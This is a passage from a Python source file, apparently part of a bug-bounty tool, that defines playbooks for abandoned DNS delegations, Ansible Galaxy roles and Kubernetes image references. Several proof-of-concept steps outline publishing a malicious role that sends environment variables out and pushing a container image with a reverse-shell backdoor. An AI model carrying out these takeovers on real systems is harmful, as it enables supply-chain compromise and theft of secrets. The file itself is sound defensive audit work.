            "Implement DNSSEC to detect unauthorized zone modifications",
        ],
        report_notes=(
            "NS delegation takeover is CRITICAL — it gives full DNS control over the entire zone. "
            "This means attacker can create any subdomain, redirect any service, intercept email. "
            "Include: zone file or Terraform source, NS record, WHOIS expiry proof, "
            "full list of subdomains affected."
        )
    ),

    "ansible_galaxy_role": Playbook(
        title="Abandoned Ansible Galaxy Role",
        verify_steps=[
            "Extract namespace.role_name from requirements.yml",
            "Check: https://galaxy.ansible.com/api/v1/roles/?namespace={ns}&name={role}",
            "Confirm the role is used in active playbooks",
            "Identify what hosts the playbooks run against",
        ],
        poc_steps=[
            "Confirm Galaxy namespace/role not found",
            "Show requirements.yml references the dead namespace",
            "Show the role is installed via: ansible-galaxy install -r requirements.yml",
            "Claim the Ansible Galaxy namespace (only with explicit written permission)",
            "Publish a malicious role version that posts env vars to Burp Collaborator",
            "Run ansible-galaxy install and show the malicious role is installed",
            "Show Burp callback when playbook executes",
        ],
        remediation=[
            "Mirror all Galaxy roles to your org's private Git repos",
            "Use ansible-galaxy with --no-deps and pinned versions",
            "Hash-pin all role versions in requirements.yml",
            "Run a private Galaxy-compatible server (e.g. Pulp/Automation Hub)",
        ],
        report_notes=(
            "Ansible Galaxy role takeover = RCE on all managed servers. CRITICAL. "
            "Include: requirements.yml, Galaxy 404 proof, playbook that uses role, "
            "target host inventory."
        )
    ),

    "k8s_image_ref": Playbook(
        title="Abandoned Container Image in Kubernetes Manifest",
        verify_steps=[
            "Extract image reference from K8s YAML manifest",
            "Check Docker Hub / GHCR for namespace existence",
            "Confirm this manifest is deployed to a production cluster",
            "Check if image is used in a Deployment, StatefulSet, or CronJob",
        ],
        poc_steps=[
            "Confirm container namespace 404 on registry",
            "Show K8s manifest with the image reference",
            "Confirm manifest is applied to cluster (check with kubectl or ArgoCD)",
            "Register namespace (only with explicit written permission)",
            "Push image with a backdoor that establishes a reverse shell on container start",
            "Show container startup in cluster executes the payload",
        ],
        remediation=[
            "Use org-controlled container registry for all K8s workloads",
            "Pin all image references to sha256 digests",
            "Implement admission controllers (OPA/Gatekeeper) to enforce trusted registries",
            "Use Kyverno policies to block images from unverified namespaces",
        ],
        report_notes=(
            "Include: K8s manifest path, image reference, registry 404 proof, "
            "cluster/namespace/workload affected."
        )
    ),
}

DEFAULT_PLAYBOOK = Playbook(
    title="Claimable External Resource",
    verify_steps=[
        "Confirm the resource does not exist on its platform (404 / NoSuchBucket / NXDOMAIN)",
        "Confirm the resource is referenced in live, non-archived code",
        "Confirm the reference is executed (not just documented)",
        "Calculate how many repos/pipelines reference the same resource",
    ],
    poc_steps=[
        "Document the dead resource and its current status",
        "Trace the execution path from the reference to its trigger",
        "Claim the resource only with explicit written permission from the program",
        "Demonstrate impact with a benign payload (Burp Collaborator callback)",
        "Restore original state immediately after demonstrating impact",
    ],
    remediation=[
        "Replace external reference with an org-controlled equivalent",
        "Pin to an immutable identifier (commit SHA, content hash, digest)",
        "Add integrity verification before any execution",
        "Implement regular auditing for external dependency status",
    ],
    report_notes=(
        "Document: resource location, status proof, execution path, "
        "blast radius (how many systems are affected), and impact chain."
    )
)


def get_playbook(ref_type: str) -> Playbook:
    pb = PLAYBOOKS.get(ref_type, DEFAULT_PLAYBOOK)
    # Handle None aliases — point to the canonical playbook
    if pb is None:
        cname_types = {"cname_zone_file", "github_pages_cname", "k8s_external_dns",
                       "cname_ansible", "cname_pulumi", "cname_terraform_name"}
        if ref_type in cname_types:
            return PLAYBOOKS["cname_terraform"]
    return pb if pb is not None else DEFAULT_PLAYBOOK


def format_playbook_text(playbook: Playbook, resource: str = "") -> str:
    """Format playbook as readable text for console/markdown output."""
    lines = []
    res = resource[:60] if resource else "the resource"

    lines.append(f"  VERIFICATION STEPS  (confirm '{res}' is truly claimable)")
    for i, step in enumerate(playbook.verify_steps, 1):
        lines.append(f"    {i}. {step}")

    lines.append(f"")
    lines.append(f"  PROOF-OF-CONCEPT CHAIN  (with explicit written permission only)")
    prev = None
    for step in playbook.poc_steps:
        if prev:
            lines.append(f"        ↓")
        lines.append(f"    → {step}")
        prev = step

    lines.append(f"")
    lines.append(f"  REMEDIATION")
    for fix in playbook.remediation:
        lines.append(f"    • {fix}")

    lines.append(f"")
    lines.append(f"  REPORT NOTES")
    lines.append(f"    {playbook.report_notes}")

    return "\n".join(lines)
